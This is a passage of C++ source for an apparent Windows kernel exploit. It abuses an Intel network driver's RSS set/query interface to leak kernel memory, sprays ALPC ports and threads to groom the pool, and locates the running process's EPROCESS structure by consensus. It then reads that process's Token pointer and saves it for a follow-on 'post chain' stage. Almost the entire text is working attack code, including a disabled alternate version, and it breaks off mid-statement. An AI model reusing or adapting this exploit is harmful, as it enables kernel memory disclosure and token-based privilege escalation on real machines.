                &written, nullptr) != FALSE &&
      written == record.size() && FlushFileBuffers(file) != FALSE;
  CloseHandle(file);
  return ok;
}

// Find the per-adapter DOS link instead of embedding a machine-specific GUID.
// The query is read-only and rejects similarly named devices that do not
// implement the expected RSS OID. Refuse ambiguity when multiple adapters fit.
HANDLE OpenIntelProDevice() {
  std::vector<wchar_t> names(32768);
  DWORD used = 0;
  for (unsigned attempt = 0; attempt < 6; ++attempt) {
    used = QueryDosDeviceW(nullptr, names.data(),
                           static_cast<DWORD>(names.size()));
    if (used != 0) break;
    if (GetLastError() != ERROR_INSUFFICIENT_BUFFER ||
        names.size() >= 1048576)
      break;
    names.resize(names.size() * 2);
  }
  if (used == 0) {
    const DWORD error = GetLastError();
    std::printf("DISCOVERY_ERROR|stage=enumerate_dos_devices|win32=%lu\n",
                error);
    SetLastError(error);
    return INVALID_HANDLE_VALUE;
  }
  HANDLE selected = INVALID_HANDLE_VALUE;
  std::wstring selected_path;
  size_t dos_names = 0;
  size_t candidates = 0;
  size_t opened = 0;
  size_t valid = 0;
  for (size_t pos = 0; pos < used;) {
    size_t end = pos;
    while (end < used && names[end] != L'\0') ++end;
    if (end == pos || end == used) break;
    std::wstring name(names.data() + pos, end - pos);
    pos = end + 1;
    ++dos_names;
    if (name.size() <= 10 ||
        _wcsnicmp(name.c_str(), L"INTELPRO_{", 10) != 0 ||
        name.back() != L'}')
      continue;
    ++candidates;
    const std::wstring path = std::wstring(L"\\\\.\\") + name;
    HANDLE handle = CreateFileW(path.c_str(), 0,
                                FILE_SHARE_READ | FILE_SHARE_WRITE |
                                    FILE_SHARE_DELETE,
                                nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL,
                                nullptr);
    if (handle == INVALID_HANDLE_VALUE) {
      std::printf("DISCOVERY_CANDIDATE|path=%ls|open=0|win32=%lu\n",
                  path.c_str(), GetLastError());
      continue;
    }
    ++opened;
    const IoResult query = QueryRss(handle);
    const bool accepted =
        query.ok && query.status == 0 && query.bytes >= kWrapperBytes &&
        query.result_length >= kRssHeaderBytesRevision2 &&
        query.result_length <= query.bytes - kWrapperBytes;
    std::printf("DISCOVERY_CANDIDATE|path=%ls|open=1|rss_query_ok=%u|"
                "win32=%lu|ndis=0x%08lx|bytes=%lu|length=%lu|accepted=%u\n",
                path.c_str(), query.ok, query.gle, query.status, query.bytes,
                query.result_length, accepted);
    if (accepted) {
      ++valid;
      if (selected == INVALID_HANDLE_VALUE) {
        selected = handle;
        selected_path = path;
        continue;
      }
    }
    CloseHandle(handle);
  }
  std::printf("DISCOVERY|dos_names=%zu|candidates=%zu|opened=%zu|valid=%zu\n",
              dos_names, candidates, opened, valid);
  if (valid != 1 && selected != INVALID_HANDLE_VALUE) {
    CloseHandle(selected);
    selected = INVALID_HANDLE_VALUE;
  }
  if (valid == 1) {
    std::printf("DISCOVERY_SELECTED|path=%ls\n", selected_path.c_str());
    SetLastError(ERROR_SUCCESS);
  } else {
    std::puts(valid == 0
                  ? "DISCOVERY_HINT|no_usable_intelpro_interface_on_this_system"
                  : "DISCOVERY_HINT|multiple_usable_intelpro_interfaces");
    SetLastError(valid == 0 ? ERROR_NOT_FOUND : ERROR_MORE_DATA);
  }
  return selected;
}

} // namespace

int wmain(int argc, wchar_t** argv) {
  const bool check_device =
      argc == 2 && std::wcscmp(argv[1], L"--check-device") == 0;
  const bool hold = argc == 2 && std::wcscmp(argv[1], L"--hold") == 0;
  if (argc != 1 && !check_device && !hold) {
    std::puts("usage: e1i_token_direct.exe [--check-device|--hold]");
    return 1;
  }
  const bool auto_release = !hold;
  setvbuf(stdout, nullptr, _IONBF, 0);
  PrintIdentity();

  HANDLE handle = OpenIntelProDevice();
  std::printf("OPEN|ok=%u|gle=%lu|handle=0x%llx\n",
              handle != INVALID_HANDLE_VALUE, GetLastError(),
              static_cast<unsigned long long>(
                  reinterpret_cast<std::uintptr_t>(handle)));
  if (handle == INVALID_HANDLE_VALUE)
    return 2;
  if (check_device) {
    CloseHandle(handle);
    return 0;
  }

  const IoResult baseline_query = QueryRss(handle);
  PrintIo("BASELINE_QUERY", baseline_query);
  std::vector<BYTE> baseline;
  std::vector<BYTE> baseline_key;
  if (!ExtractPayload(baseline_query, &baseline) ||
      !ExtractKey(baseline, &baseline_key) ||
      baseline_key.size() != kSecretBytes) {
    CloseHandle(handle);
    return 3;
  }
  PrintBytes("BASELINE_KEY|hex=", baseline_key);
  const IoResult control =
      SetRss(handle, baseline, static_cast<DWORD>(baseline.size()), 4096);
  PrintIo("EXACT_BASELINE_SET_CONTROL", control);
  std::vector<BYTE> control_key;
  if (!QueryKeySilent(handle, &control_key) || control_key != baseline_key) {
    Restore(handle, baseline);
    CloseHandle(handle);
    return 4;
  }

  TdxGroom groom;
  if (!BuildTdxGroom(&groom)) {
    CleanupGroom(&groom);
    Restore(handle, baseline);
    CloseHandle(handle);
    return 5;
  }
  AlpcSpray spray;
  if (!BuildAlpcSpray(&spray)) {
    CleanupAlpcSpray(&spray);
    CleanupGroom(&groom);
    Restore(handle, baseline);
    CloseHandle(handle);
    return 6;
  }
  ThreadSpray live_threads;
  if (!BuildLiveThreadSpray(&live_threads)) {
    CleanupThreadSpray(&live_threads);
    CleanupAlpcSpray(&spray);
    CleanupGroom(&groom);
    Restore(handle, baseline);
    CloseHandle(handle);
    return 14;
  }

  constexpr DWORD kBlindglassProbeOffsets[] = {
      0x3d4u, 0x274u, 0x284u, 0x294u, 0x2a4u, 0x2b4u, 0x2c4u, 0x2d4u,
      0x2e4u, 0x2f4u, 0x304u, 0x314u, 0x324u, 0x334u, 0x344u, 0x354u,
      0x364u, 0x374u, 0x384u, 0x394u, 0x3b4u, 0x3c4u, 0x3e4u, 0x3f4u,
      0x404u, 0x414u, 0x424u, 0x434u, 0x444u, 0x454u,
  };
  constexpr DWORD kBlindglassOutputCapacities[] = {0x280u, 0x2a0u, 0x270u,
                                                   0x25cu};
  constexpr size_t kBlindglassGeometries =
      _countof(kBlindglassProbeOffsets) * _countof(kBlindglassOutputCapacities);
  const DWORD logical_length = static_cast<DWORD>(baseline.size());
  std::uint64_t blindglass_eprocess = 0;
  DWORD blindglass_offset = 0;
  DWORD blindglass_output_capacity = 0;
  const char *blindglass_alignment = "none";
  std::map<std::uint64_t, CandidateConsensus> candidate_consensus;
  std::map<std::uint64_t, size_t> candidate_first_round;
  std::map<std::uint64_t, DWORD> candidate_offset;
  std::map<std::uint64_t, DWORD> candidate_capacity;
  std::vector<std::uint64_t> acquisition_bases;
  size_t blindglass_round = 0;
  size_t blindglass_requests = 0;
  std::printf("BLINDGLASS_PROTOCOL|probe_offsets=%zu|output_capacities=%zu|"
              "probe_geometries=%zu|maximum_requests=%zu|"
              "candidate_gate=eprocess-aligned-consensus|"
              "consensus_observations=%zu|consensus_positions=%u|"
              "consensus_geometries=%u|"
              "recurrent_observations=%zu|recurrent_capacities=%u|"
              "candidate_selection=most-observed-forward-reachable|"
              "live_thread_spray=%zu|thread_handles_held_until_final_cleanup=1|"
              "address_oracle=none\n",
              _countof(kBlindglassProbeOffsets),
              _countof(kBlindglassOutputCapacities), kBlindglassGeometries,
              kBlindglassRounds, kConsensusObservations, kConsensusPositions,
              kConsensusGeometries, kRecurrentObservations,
              kRecurrentCapacities, kLiveThreadCount);
  for (size_t round = 0; round < kBlindglassRounds; ++round) {
    const size_t geometry = round % kBlindglassGeometries;
    const size_t offset_index = geometry % _countof(kBlindglassProbeOffsets);
    const size_t capacity_index = geometry / _countof(kBlindglassProbeOffsets);
    const BlindglassProbe probe = {kBlindglassProbeOffsets[offset_index],
                                   kBlindglassOutputCapacities[capacity_index]};
    const std::vector<BYTE> blindglass_request =
        MakeKeyOnlyRequest(baseline, probe.key_offset, baseline.size());
    const IoResult set = SetRss(handle, blindglass_request, logical_length,
                                probe.output_capacity);
    ++blindglass_requests;
    if (!set.ok || set.status != 0) {
      std::printf("BLINDGLASS_SET_FAILED|round=%zu|key_offset=0x%08lx|"
                  "output_capacity=0x%08lx|ok=%u|gle=%lu|status=0x%08lx\n",
                  round, probe.key_offset, probe.output_capacity, set.ok,
                  set.gle, static_cast<unsigned long>(set.status));
      break;
    }
    std::vector<BYTE> leaked;
    if (!QueryKeySilent(handle, &leaked)) {
      std::printf("BLINDGLASS_QUERY_FAILED|round=%zu\n", round);
      break;
    }
    const std::uint64_t qword0 = Read<std::uint64_t>(leaked, 0);
    const std::uint64_t qword1 = Read<std::uint64_t>(leaked, 8);
    const std::uint64_t qword2 = Read<std::uint64_t>(leaked, 16);
    const std::uint64_t qword3 = Read<std::uint64_t>(leaked, 24);
    const std::uint64_t qword4 = Read<std::uint64_t>(leaked, 32);
    std::uint64_t acquisition_base = 0;
    unsigned pair_mask = 0;
    if (ExtractSelfBase(leaked, probe.key_offset, &acquisition_base,
                        &pair_mask)) {
      acquisition_bases.push_back(acquisition_base);
      std::printf("BLINDGLASS_SELF_BASE|round=%zu|key_offset=0x%08lx|"
                  "output_capacity=0x%08lx|pair_mask=0x%x|"
                  "base=0x%016llx\n",
                  round, probe.key_offset, probe.output_capacity, pair_mask,
                  static_cast<unsigned long long>(acquisition_base));
    }
    const std::uint64_t qwords[] = {qword0, qword1, qword2, qword3, qword4};
    const unsigned geometry_bit = 1u << static_cast<unsigned>(offset_index);
    for (size_t position = 0; position < _countof(qwords); ++position) {
      const std::uint64_t candidate = qwords[position];
      if (!IsEprocessAligned(candidate))
        continue;
      CandidateConsensus &consensus = candidate_consensus[candidate];
      ++consensus.observations;
      consensus.position_mask |= 1u << static_cast<unsigned>(position);
      consensus.geometry_mask |= geometry_bit;
      consensus.capacity_mask |= 1u << static_cast<unsigned>(capacity_index);
      if (consensus.observations == 1) {
        candidate_first_round[candidate] = round;
        candidate_offset[candidate] = probe.key_offset;
        candidate_capacity[candidate] = probe.output_capacity;
      }
      if (consensus.observations == 1 ||
          consensus.observations == kConsensusObservations) {
        std::printf("BLINDGLASS_CONSENSUS_CANDIDATE|round=%zu|"
                    "candidate=0x%016llx|observations=%zu|"
                    "position_mask=0x%x|geometry_mask=0x%x|capacity_mask=0x%x|"
                    "key_offset=0x%08lx|output_capacity=0x%08lx\n",
                    round, static_cast<unsigned long long>(candidate),
                    consensus.observations, consensus.position_mask,
                    consensus.geometry_mask, consensus.capacity_mask,
                    probe.key_offset, probe.output_capacity);
      }
    }
  }
  size_t selected_count = 0;
  std::uint64_t selected_delta = UINT64_MAX;
  for (const auto &entry : candidate_consensus) {
    const unsigned positions = CountBits(entry.second.position_mask);
    const unsigned geometries = CountBits(entry.second.geometry_mask);
    const unsigned capacities = CountBits(entry.second.capacity_mask);
    const bool cross_geometry_gate =
        entry.second.observations >= kConsensusObservations &&
        positions >= kConsensusPositions && geometries >= kConsensusGeometries;
    const bool recurrent_slot_gate =
        entry.second.observations >= kRecurrentObservations &&
        capacities >= kRecurrentCapacities;
    if (!cross_geometry_gate && !recurrent_slot_gate)
      continue;
    if (entry.first > UINT64_MAX - kEprocessUniqueProcessIdWindow)
      continue;
    const std::uint64_t identity_target =
        entry.first + kEprocessUniqueProcessIdWindow;
    std::uint64_t best_delta = UINT64_MAX;
    for (const std::uint64_t base : acquisition_bases) {
      if (IsPositiveTargetReachable(identity_target, base)) {
        const std::uint64_t delta = identity_target - (base + kWrapperBytes);
        best_delta = (std::min)(best_delta, delta);
      }
    }
    std::printf("BLINDGLASS_CONSENSUS_SCORE|candidate=0x%016llx|"
                "observations=%zu|positions=%u|geometries=%u|"
                "capacities=%u|cross_geometry_gate=%u|"
                "recurrent_slot_gate=%u|forward_reachable=%u|"
                "best_delta=0x%016llx\n",
                static_cast<unsigned long long>(entry.first),
                entry.second.observations, positions, geometries, capacities,
                cross_geometry_gate, recurrent_slot_gate,
                best_delta != UINT64_MAX,
                static_cast<unsigned long long>(best_delta));
    if (best_delta != UINT64_MAX &&
        (entry.second.observations > selected_count ||
         (entry.second.observations == selected_count &&
          best_delta < selected_delta))) {
      blindglass_eprocess = entry.first;
      selected_count = entry.second.observations;
      selected_delta = best_delta;
    }
  }
  if (blindglass_eprocess != 0) {
    blindglass_offset = candidate_offset[blindglass_eprocess];
    blindglass_output_capacity = candidate_capacity[blindglass_eprocess];
    blindglass_alignment = "consensus-forward";
    blindglass_round = candidate_first_round[blindglass_eprocess];
    std::printf(
        "BLINDGLASS_SELECTED|round=%zu|eprocess=0x%016llx|"
        "alignment=%s|key_offset=0x%08lx|"
        "output_capacity=0x%08lx|observations=%zu|"
        "best_forward_delta=0x%016llx|address_oracle=none\n",
        blindglass_round, static_cast<unsigned long long>(blindglass_eprocess),
        blindglass_alignment, blindglass_offset, blindglass_output_capacity,
        selected_count, static_cast<unsigned long long>(selected_delta));
  }
  if (blindglass_eprocess == 0 ||
      blindglass_eprocess > UINT64_MAX - kEprocessTokenOffset) {
    std::printf("BLINDGLASS_GATE_FAILED|requests=%zu\n", blindglass_requests);
    const bool restore_ok = Restore(handle, baseline);
    std::vector<BYTE> final_key;
    const bool final_ok = QueryAndPrintKey(handle, "FINAL_QUERY", &final_key);
    const bool restore_match =
        restore_ok && final_ok && final_key == baseline_key;
    std::printf("FINAL_RESTORE_MATCH|value=%u\n", restore_match);
    const size_t port_count = spray.ports.size();
    CleanupThreadSpray(&live_threads);
    CleanupAlpcSpray(&spray);
    CleanupGroom(&groom);
    CloseHandle(handle);
    std::printf("SUMMARY|blindglass_requests=%zu|valid_observations=0|"
                "token_attempted=0|token_returned=0|"
                "token_pointer_plausible=0|address_oracle=none|"
                "rss_restored=%u|post_chain_released=0|ports_released=%zu\n",
                blindglass_requests, restore_match, port_count);
    return 12;
  }
  const std::uint64_t identity_target =
      blindglass_eprocess + kEprocessUniqueProcessIdWindow;
  const std::uint64_t blindglass_token_target =
      blindglass_eprocess + kEprocessTokenOffset;
  std::printf("NO_ADDRESS_ORACLE|value=1|"
              "eprocess_source=consensus_returned_qword|"
              "eprocess=0x%016llx|identity_target=0x%016llx|"
              "token_target=0x%016llx|eprocess_token_offset=0x%llx\n",
              static_cast<unsigned long long>(blindglass_eprocess),
              static_cast<unsigned long long>(identity_target),
              static_cast<unsigned long long>(blindglass_token_target),
              static_cast<unsigned long long>(kEprocessTokenOffset));

  DependentReadResult identity_read;
  const bool identity_returned =
      PerformDependentRead(handle, baseline, logical_length, identity_target,
                           "eprocess_identity", &identity_read);
  const std::uint64_t unique_process_id =
      identity_returned ? Read<std::uint64_t>(identity_read.key, 8) : 0;
  const std::uint64_t active_flink =
      identity_returned ? Read<std::uint64_t>(identity_read.key, 16) : 0;
  const std::uint64_t active_blink =
      identity_returned ? Read<std::uint64_t>(identity_read.key, 24) : 0;
  const bool identity_shape_valid =
      identity_returned && unique_process_id != 0 &&
      unique_process_id <= UINT32_MAX &&
      IsCanonicalKernelPointer(active_flink) &&
      IsCanonicalKernelPointer(active_blink) && (active_flink & 7u) == 0 &&
      (active_blink & 7u) == 0 && active_flink != active_blink;
  std::printf("EPROCESS_IDENTITY_RESULT|returned=%u|shape_valid=%u|"
              "candidate=0x%016llx|unique_process_id=%llu|"
              "active_flink=0x%016llx|active_blink=0x%016llx\n",
              identity_returned, identity_shape_valid,
              static_cast<unsigned long long>(blindglass_eprocess),
              static_cast<unsigned long long>(unique_process_id),
              static_cast<unsigned long long>(active_flink),
              static_cast<unsigned long long>(active_blink));

  // The current-boot first list link can be the kernel's process-list head,
  // outside this primitive's forward 32-bit offset window. A same-PID read
  // establishes the attacker-owned EPROCESS before probing its Token field.
  const bool backlink_returned = false;
  const bool list_invariant_valid = false;
  const bool same_process_gate =
      identity_shape_valid && unique_process_id == GetCurrentProcessId();
  std::printf("EPROCESS_LIST_INVARIANT|attempted=0|returned=0|valid=0|"
              "reason=skipped-unreachable-head\n");
  std::printf("DIRECT_TOKEN_GATE|same_process=%u|pid=%llu|"
              "token_offset=0x%llx|source=ntoskrnl-29708-static\n",
              same_process_gate,
              static_cast<unsigned long long>(unique_process_id),
              static_cast<unsigned long long>(kEprocessTokenOffset));

  DependentReadResult token_read;
  const bool token_returned =
      same_process_gate &&
      PerformDependentRead(handle, baseline, logical_length,
                           blindglass_token_target, "eprocess_token",
                           &token_read);
  const std::uint64_t observed_token =
      token_returned ? Read<std::uint64_t>(token_read.key, 0) : 0;
  const std::uint64_t observed_token_pointer = observed_token & ~0xfull;
  const bool token_pointer_plausible =
      token_returned && IsCanonicalKernelPointer(observed_token_pointer);
  std::printf("BLINDGLASS_EPROCESS_CHASE_RESULT|identity_valid=%u|"
              "list_invariant_valid=%u|token_returned=%u|"
              "token_pointer_plausible=%u|eprocess=0x%016llx|pid=%llu|"
              "token_target=0x%016llx|observed_token=0x%016llx|"
              "observed_pointer=0x%016llx|dependent_reads=%u|"
              "address_oracle=none\n",
              identity_shape_valid, list_invariant_valid, token_returned,
              token_pointer_plausible,
              static_cast<unsigned long long>(blindglass_eprocess),
              static_cast<unsigned long long>(unique_process_id),
              static_cast<unsigned long long>(blindglass_token_target),
              static_cast<unsigned long long>(observed_token),
              static_cast<unsigned long long>(observed_token_pointer),
              static_cast<unsigned>(identity_returned) +
                  static_cast<unsigned>(backlink_returned) +
                  static_cast<unsigned>(token_returned));
  const bool persisted =
      token_pointer_plausible &&
      PersistDirectTokenResult(
          blindglass_eprocess, blindglass_round, token_read.predicted_base,
          token_read.target, token_read.key_offset, token_read.output_capacity,
          observed_token, token_read.key, token_read.round,
          token_read.forward_count);
  std::printf("BLINDGLASS_EPROCESS_CHASE_RESULT_PERSISTED|value=%u\n",
              persisted);

#if 0

  constexpr DWORD kProbeOffsets[] = {
      0x3d4u, 0x274u, 0x284u, 0x294u, 0x2a4u, 0x2b4u, 0x2c4u, 0x2d4u,
      0x2e4u, 0x2f4u, 0x304u, 0x314u, 0x324u, 0x334u, 0x344u, 0x354u,
      0x364u, 0x374u, 0x384u, 0x394u, 0x3b4u, 0x3c4u, 0x3e4u, 0x3f4u,
      0x404u, 0x414u, 0x424u, 0x434u, 0x444u, 0x454u,
  };
  constexpr DWORD kProbeOutputCapacities[] = {
      0x280u,
      0x2a0u,
      0x270u,
      0x25cu,
  };
  static_assert(kDiscoveryRounds % _countof(kProbeOutputCapacities) == 0);
  constexpr size_t kRoundsPerCapacity =
      kDiscoveryRounds / _countof(kProbeOutputCapacities);
  std::vector<BYTE> token_request =
      MakeKeyOnlyRequest(baseline, 0x274u, baseline.size());
  std::vector<DiscoveryObservation> observations;
  observations.reserve(kDiscoveryRounds);
  size_t scan_index = 0;
  bool follower_probe = false;
  size_t follower_depth = 0;
  DWORD follower_offset = 0;
  std::uint64_t scanner_base = 0;
  using TransitionKey = std::tuple<DWORD, DWORD, std::uint64_t>;
  std::map<TransitionKey, std::map<std::uint64_t, size_t>>
      scanner_first_transitions;
  std::map<TransitionKey, std::map<std::uint64_t, size_t>>
      follower_second_transitions;
  bool token_attempted = false;
  bool token_returned = false;
  std::uint64_t selected_token_base = 0;
  std::uint64_t selected_predecessor = 0;
  std::uint64_t selected_token_target = 0;
  std::uint64_t observed_token = 0;
  DWORD selected_token_offset = 0;
  DWORD selected_output_capacity = 0;
  size_t selected_round = 0;
  size_t selected_forward_count = 0;
  size_t selected_reverse_count = 0;
  IoResult token_set;
  std::vector<BYTE> token_key;

  for (size_t round = 0; round < kDiscoveryRounds; ++round) {
    const size_t capacity_index = round / kRoundsPerCapacity;
    const DWORD probe_output_capacity = kProbeOutputCapacities[capacity_index];
    if (round % kRoundsPerCapacity == 0) {
      follower_probe = false;
      follower_depth = 0;
      std::printf("CAPACITY_BEGIN|index=%zu|output_capacity=0x%08lx|"
                  "round=%zu|rounds=%zu\n",
                  capacity_index, probe_output_capacity, round,
                  kRoundsPerCapacity);
    }
    const bool was_follower = follower_probe;
    const DWORD probe_offset =
        was_follower ? follower_offset
                     : kProbeOffsets[scan_index++ % _countof(kProbeOffsets)];
    const std::vector<BYTE> request =
        MakeKeyOnlyRequest(baseline, probe_offset, baseline.size());
    const IoResult set =
        SetRss(handle, request, logical_length, probe_output_capacity);
    if (!set.ok || set.status != 0) {
      std::printf("DISCOVERY_SET_FAILED|round=%zu|ok=%u|gle=%lu|"
                  "status=0x%08lx\n",
                  round, set.ok, set.gle, set.status);
      break;
    }
    std::vector<BYTE> leaked;
    if (!QueryKeySilent(handle, &leaked)) {
      std::printf("DISCOVERY_QUERY_FAILED|round=%zu\n", round);
      break;
    }
    std::printf(
        "RAW_SAMPLE|round=%zu|output_capacity=0x%08lx|"
        "key_offset=0x%08lx|"
        "q0=0x%016llx|q1=0x%016llx|q2=0x%016llx|"
        "q3=0x%016llx|q4=0x%016llx|hex=",
        round, probe_output_capacity, probe_offset,
        static_cast<unsigned long long>(Read<std::uint64_t>(leaked, 0)),
        static_cast<unsigned long long>(Read<std::uint64_t>(leaked, 8)),
        static_cast<unsigned long long>(Read<std::uint64_t>(leaked, 16)),
        static_cast<unsigned long long>(Read<std::uint64_t>(leaked, 24)),
        static_cast<unsigned long long>(Read<std::uint64_t>(leaked, 32)));
    for (BYTE value : leaked)
      std::printf("%02x", value);
    std::printf("\n");
    std::uint64_t base = 0;
    unsigned self_pair_mask = 0;
    if (!ExtractSelfBase(leaked, probe_offset, &base, &self_pair_mask)) {
      follower_probe = false;
      follower_depth = 0;
      continue;
    }
    std::printf("SELF_BASE_OBSERVATION|round=%zu|output_capacity=0x%08lx|"
                "key_offset=0x%08lx|pair_mask=0x%x|base=0x%016llx|"
                "recognizer=adjacent-equal-all-qwords-low12-cc0\n",
                round, probe_output_capacity, probe_offset, self_pair_mask,
                static_cast<unsigned long long>(base));
    if (was_follower) {
      auto &successors =
          follower_depth == 1
              ? scanner_first_transitions[{probe_output_capacity, probe_offset,
                                           scanner_base}]
              : follower_second_transitions[{probe_output_capacity,
                                             probe_offset, scanner_base}];
      const size_t count = ++successors[base];
      observations.push_back({round, probe_offset, base, false, 0, count, 0, 0,
                              0, follower_depth});
      if (follower_depth < 2) {
        scanner_base = base;
        ++follower_depth;
      } else {
        follower_probe = false;
        follower_depth = 0;
      }
      continue;
    }

    std::uint64_t predicted_successor = 0;
    size_t transition_count = 0;
    const auto transition = scanner_first_transitions.find(
        {probe_output_capacity, probe_offset, base});
    if (transition != scanner_first_transitions.end() &&
        transition->second.size() == 1) {
      predicted_successor = transition->second.begin()->first;
      transition_count = transition->second.begin()->second;
    }
    std::uint64_t predicted_second_successor = 0;
    size_t reverse_transition_count = 0;
    const auto reverse_transition = follower_second_transitions.find(
        {probe_output_capacity, probe_offset, predicted_successor});
    if (predicted_successor != 0 &&
        reverse_transition != follower_second_transitions.end() &&
        reverse_transition->second.size() == 1) {
      predicted_second_successor = reverse_transition->second.begin()->first;
      reverse_transition_count = reverse_transition->second.begin()->second;
    }
    const bool conditioned_one_step =
        transition_count >= kRequiredTransitionObservations &&
        reverse_transition_count >= kRequiredTransitionObservations &&
        predicted_successor != base &&
        IsPositiveTargetReachable(blindglass_token_target, predicted_successor);
    const std::uint64_t direct_token_target =
        conditioned_one_step ? blindglass_token_target : 0;
    observations.push_back({round, probe_offset, base, true,
                            predicted_successor, transition_count,
                            predicted_second_successor,
                            reverse_transition_count, direct_token_target, 0});
    if (direct_token_target == 0) {
      follower_probe = true;
      follower_depth = 1;
      follower_offset = probe_offset;
      scanner_base = base;
      continue;
    }

    const std::uint64_t token_offset64 =
        direct_token_target - (predicted_successor + kWrapperBytes);
    if (token_offset64 > UINT32_MAX - kSecretBytes)
      continue;
    selected_token_base = predicted_successor;
    selected_predecessor = base;
    selected_token_target = direct_token_target;
    selected_token_offset = static_cast<DWORD>(token_offset64);
    selected_output_capacity = probe_output_capacity;
    selected_round = round;
    selected_forward_count = transition_count;
    selected_reverse_count = reverse_transition_count;
    Write<DWORD>(token_request, 0x18, selected_token_offset);
    token_attempted = true;
    token_set =
        SetRss(handle, token_request, logical_length, probe_output_capacity);
    if (token_set.ok && token_set.status == 0 &&
        QueryKeySilent(handle, &token_key)) {
      token_returned = true;
      observed_token = Read<std::uint64_t>(token_key, 0);
    }
    break;
  }

  const size_t print_start =
      observations.size() > 64 ? observations.size() - 64 : 0;
  for (size_t index = print_start; index < observations.size(); ++index) {
    const DiscoveryObservation &item = observations[index];
    std::printf(
        "DISCOVERY_OBSERVATION|round=%zu|key_offset=0x%08lx|"
        "base=0x%016llx|scanner=%u|predicted_successor=0x%016llx|"
        "transition_count=%zu|predicted_second_successor=0x%016llx|"
        "reverse_transition_count=%zu|selected_target=0x%016llx|"
        "follower_depth=%zu\n",
        item.round, item.key_offset, static_cast<unsigned long long>(item.base),
        item.scanner_observation,
        static_cast<unsigned long long>(item.predicted_successor),
        item.transition_count,
        static_cast<unsigned long long>(item.predicted_second_successor),
        item.reverse_transition_count,
        static_cast<unsigned long long>(item.selected_target),
        item.follower_depth);
  }
  for (const auto &source : scanner_first_transitions) {
    for (const auto &successor : source.second) {
      std::printf("SCANNER_FIRST_TRANSITION|output_capacity=0x%08lx|"
                  "key_offset=0x%08lx|source=0x%016llx|"
                  "successor=0x%016llx|count=%zu|"
                  "source_successor_cardinality=%zu\n",
                  std::get<0>(source.first), std::get<1>(source.first),
                  static_cast<unsigned long long>(std::get<2>(source.first)),
                  static_cast<unsigned long long>(successor.first),
                  successor.second, source.second.size());
    }
  }
  for (const auto &source : follower_second_transitions) {
    for (const auto &successor : source.second) {
      std::printf("FOLLOWER_SECOND_TRANSITION|output_capacity=0x%08lx|"
                  "key_offset=0x%08lx|source=0x%016llx|"
                  "successor=0x%016llx|count=%zu|"
                  "source_successor_cardinality=%zu\n",
                  std::get<0>(source.first), std::get<1>(source.first),
                  static_cast<unsigned long long>(std::get<2>(source.first)),
                  static_cast<unsigned long long>(successor.first),
                  successor.second, source.second.size());
    }
  }
  std::printf("DISCOVERY_SUMMARY|maximum_rounds=%zu|valid_observations=%zu|"
              "required_transition_observations=%zu|token_attempted=%u|"
              "same_offset_follower_depth=2|"
              "transition_keyed_by_capacity_and_offset=1|"
              "scanner_first_and_follower_second_separated=1|"
              "self_pair_recognizer=adjacent-equal-all-qwords-low12-cc0|"
              "excluded_offset_0x3a4=1\n",
              kDiscoveryRounds, observations.size(),
              kRequiredTransitionObservations, token_attempted);

  if (token_attempted) {
    std::printf("BLINDGLASS_TOKEN_GEOMETRY|round=%zu|transition_count=%zu|"
                "reverse_transition_count=%zu|predecessor=0x%016llx|"
                "predicted_base=0x%016llx|"
                "target=0x%016llx|eprocess_token_offset=0x%llx|"
                "key_offset=0x%08lx|output_capacity=0x%08lx|"
                "conditioned_one_step=1|external_gate_after_qualifier=0\n",
                selected_round, selected_forward_count, selected_reverse_count,
                static_cast<unsigned long long>(selected_predecessor),
                static_cast<unsigned long long>(selected_token_base),
                static_cast<unsigned long long>(selected_token_target),
                static_cast<unsigned long long>(kEprocessTokenOffset),
                selected_token_offset, selected_output_capacity);
    PrintIo("TOKEN_SET", token_set);
  }
  if (token_returned) {
    PrintBytes("TOKEN_KEY|hex=", token_key);
    PrintCanonicalWindows("TOKEN_CANONICAL64", token_key);
  }
  const std::uint64_t observed_token_pointer = observed_token & ~0xfull;
  const bool token_pointer_plausible =
      token_returned && IsCanonicalKernelPointer(observed_token_pointer);
  std::printf("BLINDGLASS_TOKEN_RESULT|attempted=%u|returned=%u|"
              "pointer_plausible=%u|eprocess=0x%016llx|"
              "target=0x%016llx|observed_token=0x%016llx|"
              "observed_pointer=0x%016llx|address_oracle=none\n",
              token_attempted, token_returned, token_pointer_plausible,
              static_cast<unsigned long long>(blindglass_eprocess),
              static_cast<unsigned long long>(blindglass_token_target),
              static_cast<unsigned long long>(observed_token),
              static_cast<unsigned long long>(observed_token_pointer));
  const bool persisted =
      token_returned &&
      PersistDirectTokenResult(blindglass_eprocess, blindglass_round,
                               selected_token_base, selected_token_target,
                               selected_token_offset, selected_output_capacity,
                               observed_token, token_key, selected_round,
                               selected_forward_count);
  std::printf("BLINDGLASS_TOKEN_RESULT_PERSISTED|value=%u\n", persisted);
#endif

  const bool restore_ok = Restore(handle, baseline);
  std::vector<BYTE> final_key;
  const bool final_ok = QueryAndPrintKey(handle, "FINAL_QUERY", &final_key);
  const bool restore_match =
      restore_ok && final_ok && final_key == baseline_key;
  std::printf("FINAL_RESTORE_MATCH|value=%u\n", restore_match);
  const bool post_chain_ready =
      persisted && restore_match &&
      PersistPostChainReady(blindglass_eprocess, blindglass_token_target,
                            observed_token);
  std::printf("POST_CHAIN_GATE_READY|value=%u|pid=%lu|eprocess=0x%016llx|"
              "token_target=0x%016llx|observed_token=0x%016llx|"
              "rss_restored=%u|observation_window_ms=180000\n",
              post_chain_ready, GetCurrentProcessId(),
              static_cast<unsigned long long>(blindglass_eprocess),
              static_cast<unsigned long long>(blindglass_token_target),
              static_cast<unsigned long long>(observed_token), restore_match);
  bool post_chain_timed_release = false;
  const bool post_chain_released =
      post_chain_ready &&
      (auto_release || WaitForPostChainRelease(&post_chain_timed_release));
  std::printf("POST_CHAIN_GATE_RELEASE|value=%u|timed_release=%u|auto_release=%u|"
              "observation_window_ms=180000\n",
              post_chain_released, post_chain_timed_release, auto_release);
  DeleteFileW(kPostChainReadyPath);
  DeleteFileW(kPostChainReleasePath);
  const size_t port_count = spray.ports.size();
  CleanupThreadSpray(&live_threads);
  CleanupAlpcSpray(&spray);
  CleanupGroom(&groom);
  CloseHandle(handle);
  std::printf("SUMMARY|blindglass_requests=%zu|consensus_candidates=%zu|"
              "identity_returned=%u|list_invariant_valid=%u|"
              "token_attempted=%u|token_returned=%u|token_pointer_plausible=%u|"
              "address_oracle=none|rss_restored=%u|post_chain_released=%u|"
              "ports_released=%zu\n",
              blindglass_requests, candidate_consensus.size(),
              identity_returned, list_invariant_valid, token_read.attempted,
              token_returned, token_pointer_plausible, restore_match,
